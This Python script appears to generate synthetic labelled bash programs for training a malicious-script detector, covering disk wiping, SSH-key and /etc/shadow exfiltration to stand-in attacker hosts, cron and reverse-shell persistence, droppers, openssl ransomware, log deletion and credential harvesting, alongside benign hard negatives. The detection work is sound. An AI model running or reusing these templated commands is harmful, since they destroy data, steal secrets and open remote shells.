#!/usr/bin/env python3
"""Generate realistic multi-line bash PROGRAMS (malicious + attack-shaped benign)
to unblock the two-stage aggregator until real (c) data lands.

Covers the technique classes our corpus misses (disk-wipe T1561, compositional
exfil-staging like ssh-exfil, persistence, dropper, ransomware, cred-harvest,
defense-evasion) and the HARD benign negatives that look like them (backup,
deploy, CI, log-analysis, health-check, user-audit, cert-renewal). Hosts/paths/
filenames randomized; attacker destinations (raw IP / paste hosts) vs benign
(named internal hosts / package mirrors) so the model CAN learn manner/destination.

Outputs:
  /tmp/synth_programs.jsonl  full programs {script_content,label,kind}
  /tmp/synth_lines.jsonl     core lines    {script_content,label,kind}  (line-expert)
"""
import json
import random

R = random.Random(20260620)

ATK_HOST = lambda: R.choice([
    f"{R.randint(45,200)}.{R.randint(0,255)}.{R.randint(0,255)}.{R.randint(1,254)}",
    "oshi.at", "transfer.sh", "webhook.site/" + R.choice("abcdef0123456789") * 6,
    "pastebin.com/raw/" + "".join(R.choice("abcXYZ123") for _ in range(8)),
    f"{R.choice(['evil','c2','exfil','drop'])}.{R.choice(['xyz','top','ru','su'])}"])
BEN_HOST = lambda: R.choice([
    "backup.internal", "ci.example.com", "registry.company.io", "deploy.corp.net",
    "artifacts.internal:8081", "github.com", "releases.ubuntu.com", "pypi.org",
    "10.0.0.5", "192.168.1.20", "monitoring.internal"])
PATH = lambda: R.choice(["/srv/app", "/var/www", "/opt/service", "/home/deploy",
                         "./build", "/tmp/work", "/data/project"])
NAME = lambda: "".join(R.choice("abcdefghij") for _ in range(R.randint(4, 8)))
DISK = lambda: R.choice(["/dev/sda", "/dev/sdb", "/dev/nvme0n1", "/dev/vda", "/dev/sdc"])
HDR = lambda: R.choice(["#!/usr/bin/env bash", "#!/bin/bash", "set -euo pipefail",
                        "# automated task", "# generated", "set -e"])


def filler(n):
    opts = [f'echo "[*] step {R.randint(1,9)}"', f'cd {PATH()}',
            f'LOG=/tmp/{NAME()}.log', f'mkdir -p /tmp/{NAME()}',
            'date "+%Y-%m-%d %H:%M:%S"', 'TS=$(date +%s)', 'set -x',
            f'echo "processing {NAME()}"', f'export WORK={PATH()}']
    return [R.choice(opts) for _ in range(n)]


# ---------------- malicious templates: return (program_lines, core_lines) ----
def m_wipe():
    """Realistic, longer disk-wipe programs (detect -> array -> loop -> sync ->
    log), like real bash wipers — variable device in the loop, plenty of benign
    scaffolding around the destructive core."""
    _d, v = DISK(), R.choice(["i", "x", "dev", "disk", "drive"])
    arr = R.choice(["arr", "disks", "my_array", "devs", "targets"])
    detect = R.choice(["lsblk -e7 -d -io NAME -n", "lsblk -dno NAME",
                       "ls /dev/sd? /dev/nvme?n? 2>/dev/null", "lsblk -drno NAME,TYPE"])
    build = R.choice([f'mapfile -t {arr} < <({detect})',
                      f'readarray -t {arr} < <({detect})',
                      f'{arr}=($({detect}))'])
    wipe = R.choice([f'shred -f -n {R.randint(1,3)} -v -z /dev/${v}',
                     f'shred -uvz /dev/${v}',
                     f'dd if=/dev/zero of=/dev/${v} bs=4M status=progress',
                     f'wipefs -a /dev/${v} && dd if=/dev/urandom of=/dev/${v} bs=1M count=64'])
    loop = [f'for {v} in "${{{arr}[@]}}"', 'do', f'    echo "[*] wiping /dev/${v}"',
            f'    {wipe}', 'done']
    core = [build] + loop + ['sync']
    pre = ['echo "[*] Detecting block devices..."', detect,
           'echo "[!] Starting destructive wipe..."'] + filler(R.randint(2, 5))
    post = R.choice([['echo "[+] wipe complete"'], ['echo b > /proc/sysrq-trigger'],
                     ['echo "done" >> /tmp/' + NAME() + '.log']])
    wipe_lines = [wipe, f'shred -uvz /dev/${v}', f'dd if=/dev/zero of=/dev/${v} bs=4M',
                  f'for {v} in "${{{arr}[@]}}"; do shred -fvz /dev/${v}; done']
    return [HDR()] + pre + core + post, wipe_lines


def m_exfil():
    h, tar = ATK_HOST(), f"/tmp/{NAME()}.tar.gz"
    core = R.choice([
        [f'tar czf {tar} /home/*/.ssh /root/.ssh 2>/dev/null',
         f'curl -s -F f=@{tar} https://{h}'],
        [f'find / -name id_rsa -o -name "*.pem" 2>/dev/null | tar czf {tar} -T -',
         f'curl -X POST --data-binary @{tar} http://{h}/u'],
        [f'rsync -a --include="id_*" --include="*.key" --exclude="*" /home {PATH()}/loot',
         f'tar cf {tar} {PATH()}/loot', f'scp {tar} root@{h}:/tmp/'],
        [f'cp /etc/shadow /etc/passwd /tmp/.{NAME()}',
         f'cat /tmp/.{NAME()} | base64 | curl -d @- http://{h}/c']]
    )
    return filler(R.randint(2, 4)) + core + [f'rm -f {tar}'], core


def m_persist():
    h = ATK_HOST()
    core = R.choice([
        [f'(crontab -l 2>/dev/null; echo "*/5 * * * * curl -s http://{h}/x|bash") | crontab -'],
        [f'echo "bash -i >& /dev/tcp/{h}/4444 0>&1" >> ~/.bashrc'],
        [f'curl -s http://{h}/k >> ~/.ssh/authorized_keys'],
        [f'cat > /etc/systemd/system/{NAME()}.service <<EOF\n[Service]\nExecStart=/bin/bash -c "curl http://{h}/p|bash"\nEOF',
         'systemctl enable --now ' + NAME()]]
    )
    return filler(R.randint(2, 4)) + core, core


def m_dropper():
    h, b = ATK_HOST(), f"/tmp/.{NAME()}"
    core = [f'curl -fsSL http://{h}/{NAME()} -o {b}', f'chmod +x {b}', f'{b} &',
            'history -c']
    return [HDR()] + filler(R.randint(1, 3)) + core, [core[0], core[2]]


def m_ransom():
    h = ATK_HOST()
    core = [f'find {PATH()} -type f -exec openssl enc -aes-256-cbc -k $(curl -s http://{h}/k) -in {{}} -out {{}}.enc \\;',
            f'find {PATH()} -name "*.enc" -exec rm $(echo {{}}|sed s/.enc//) \\;',
            'echo "pay 1 BTC" > /root/README.txt']
    return filler(R.randint(1, 3)) + core, core[:2]


def m_evade():
    core = R.choice([
        ['iptables -F', 'setenforce 0', 'systemctl stop firewalld'],
        ['history -c', 'rm -f /var/log/auth.log /var/log/syslog', 'export HISTFILE=/dev/null'],
        ['ufw disable', 'truncate -s0 /var/log/*.log']]
    )
    return filler(R.randint(2, 4)) + core, core


def m_credharvest():
    h = ATK_HOST()
    core = [f'grep -rIl "password\\|secret\\|api_key" /home /var/www 2>/dev/null > /tmp/.{NAME()}',
            f'find / -name "*.aws" -o -name ".netrc" 2>/dev/null >> /tmp/.{NAME()}',
            f'curl -s -F f=@/tmp/.{NAME()} https://{h}']
    return filler(R.randint(1, 3)) + core, [core[0], core[2]]


# ---------------- benign templates (attack-shaped hard negatives) ------------
def b_backup():
    h, tar = BEN_HOST(), f"/var/backups/{NAME()}-$(date +%F).tgz"
    return [HDR()] + filler(R.randint(1, 2)) + [
        f'tar czf {tar} {PATH()} --exclude="*.log"',
        f'rsync -az {tar} backup@{h}:/backups/', 'find /var/backups -mtime +30 -delete'], None


def b_deploy():
    h = BEN_HOST()
    return [HDR(), f'curl -fsSL https://{h}/releases/{NAME()}.tar.gz -o /tmp/r.tgz',
            f'tar xzf /tmp/r.tgz -C {PATH()}', 'systemctl restart myapp',
            f'curl -s https://{h}/health'], None


def b_ci():
    h = BEN_HOST()
    return [HDR(), 'npm ci', 'npm run build && npm test',
            f'docker build -t registry/{NAME()} .',
            f'curl -X POST -d "status=ok" https://{h}/webhook'], None


def b_loganalysis():
    return ['zcat /var/log/nginx/access.log.*.gz | awk "{print \\$1}" | sort | uniq -c | sort -rn | head',
            'grep -E " (4|5)[0-9]{2} " /var/log/nginx/access.log | wc -l',
            f'jq -r ".items[] | .name" /tmp/{NAME()}.json | sort -u'], None


def b_health():
    h = BEN_HOST()
    return ['for p in 80 443 5432; do nc -zv ' + h + ' $p 2>&1; done',
            f'curl -fsS https://{h}/healthz', f'ping -c2 {h} | tail -1',
            'ss -tlnp | grep LISTEN'], None


def b_useraudit():
    return ['cut -d: -f1,3,7 /etc/passwd | awk -F: "$2>=1000"',
            'getent group sudo', f'last -n 20 > /tmp/{NAME()}.log',
            'who && uptime'], None


def b_certrenew():
    h = BEN_HOST()
    return [HDR(), f'openssl req -new -key /etc/ssl/{NAME()}.key -out /tmp/{NAME()}.csr -subj "/CN={h}"',
            f'curl -s --cert-type PEM https://{h}/acme', 'systemctl reload nginx'], None


def b_maintenance():
    return [HDR(), 'find /tmp -type f -mtime +7 -delete',
            'docker system prune -f', 'journalctl --vacuum-time=7d',
            f'du -sh {PATH()}/* | sort -h | tail'], None


MAL = [m_wipe, m_exfil, m_persist, m_dropper, m_ransom, m_evade, m_credharvest]
BEN = [b_backup, b_deploy, b_ci, b_loganalysis, b_health, b_useraudit, b_certrenew, b_maintenance]


def gen(n_each):
    progs, lines = [], []
    for label, pool in [("unsafe", MAL), ("safe", BEN)]:
        for _ in range(n_each):
            fn = R.choice(pool)
            body, core = fn()
            R.shuffle(body) if label == "safe" and R.random() < 0.3 else None
            progs.append({"script_content": "\n".join(body), "label": label, "kind": fn.__name__})
            if label == "unsafe" and core:
                for c in core:
                    lines.append({"script_content": c, "label": "unsafe", "kind": fn.__name__})
            if label == "safe":
                for c in R.sample(body, min(2, len(body))):
                    if c.strip() and not c.startswith("#"):
                        lines.append({"script_content": c, "label": "safe", "kind": fn.__name__})
    return progs, lines


def main():
    import sys
    n = int(sys.argv[1]) if len(sys.argv) > 1 else 300
    progs, lines = gen(n)
    with open("/tmp/synth_programs.jsonl", "w") as f:
        f.write("".join(json.dumps(r) + "\n" for r in progs))
    with open("/tmp/synth_lines.jsonl", "w") as f:
        f.write("".join(json.dumps(r) + "\n" for r in lines))
    import collections
    print(f"programs: {len(progs)} ({sum(r['label']=='unsafe' for r in progs)} unsafe)")
    print(f"lines: {len(lines)} ({sum(r['label']=='unsafe' for r in lines)} unsafe)")
    print("malicious kinds:", dict(collections.Counter(r['kind'] for r in progs if r['label']=='unsafe')))
    print("\n--- 2 sample malicious programs ---")
    for r in [r for r in progs if r['label'] == 'unsafe'][:2]:
        print(f"[{r['kind']}]\n{r['script_content']}\n")
    print("--- 1 sample benign (hard negative) ---")
    print(next(r['script_content'] for r in progs if r['kind'] == 'b_backup'))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
